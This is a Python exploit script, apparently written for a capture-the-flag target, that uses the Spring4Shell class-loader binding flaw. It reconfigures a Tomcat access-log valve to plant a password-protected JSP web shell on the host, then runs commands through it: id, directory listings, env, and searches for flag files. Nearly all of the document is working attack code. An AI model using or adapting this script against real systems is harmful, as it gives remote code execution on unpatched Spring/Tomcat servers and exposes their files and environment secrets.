import urllib.request, urllib.parse, time, ssl
B="https://world-9d9217f8ff924ce7bc7c4ba86d-gcc35.ondigitalocean.app"
ctx=ssl.create_default_context(); ctx.check_hostname=False; ctx.verify_mode=ssl.CERT_NONE
P="class.module.classLoader.resources.context.parent.pipeline.first."
PREFIX="dossier"; STAMP="z9"   # fileDateFormat="'z9'" -> literal stamp -> forces reopen, predictable name
FNAME=f"{PREFIX}{STAMP}.jsp"
pattern=('%{c2}i if("j".equals(request.getParameter("pwd"))){ java.io.InputStream in = '
         '%{c1}i.getRuntime().exec(new String[]{"/bin/sh","-c",request.getParameter("cmd")}).getInputStream(); '
         'int a=-1; byte[] bb=new byte[4096]; while((a=in.read(bb))!=-1){ out.println(new String(bb,0,a)); } } %{suffix}i')
H={"Content-Type":"application/x-www-form-urlencoded","c1":"Runtime","c2":"<%","suffix":"%>//"}
def req(path, data=None, headers=None, method=None):
    r=urllib.request.Request(B+path, data=(data.encode() if isinstance(data,str) else data), headers=headers or {}, method=method)
    try:
        with urllib.request.urlopen(r, timeout=25, context=ctx) as resp: return resp.status, resp.read()
    except urllib.error.HTTPError as e: return e.code, e.read()
    except Exception as e: return None, str(e).encode()
body="&".join(f"{urllib.parse.quote(k,safe='')}={urllib.parse.quote(v,safe='')}" for k,v in [
    ("name","a"),("rank","b"),("division","c"),
    (P+"pattern",pattern),(P+"suffix",".jsp"),(P+"directory","webapps/ROOT"),
    (P+"prefix",PREFIX),(P+"fileDateFormat","'%s'"%STAMP),(P+"buffered","false")])
print("setup:", req("/search", body, H, "POST")[0], "fname=",FNAME, flush=True)
time.sleep(2.2)
for _ in range(4): req("/search","name=x&rank=y&division=z", H, "POST"); time.sleep(0.4)
time.sleep(1.2)
def sh(cmd):
    c,o=req(f"/{FNAME}?pwd=j&cmd="+urllib.parse.quote(cmd)); return c,o.decode("latin1","ignore")
c,o=sh("id"); print(f"[id] {c}\n{o[:400]}", flush=True)
if "uid=" in o:
    for cmd in ["ls -la /","sh -c 'cat /flag* /root/flag* /app/flag* 2>/dev/null'","env","find / -maxdepth 4 -iname '*flag*' -not -path '/proc/*' 2>/dev/null | head"]:
        c,o=sh(cmd); print(f"\n$ {cmd}\n{o[:1500]}", flush=True)
else:
    print("no shell; body:", o[:200], flush=True)
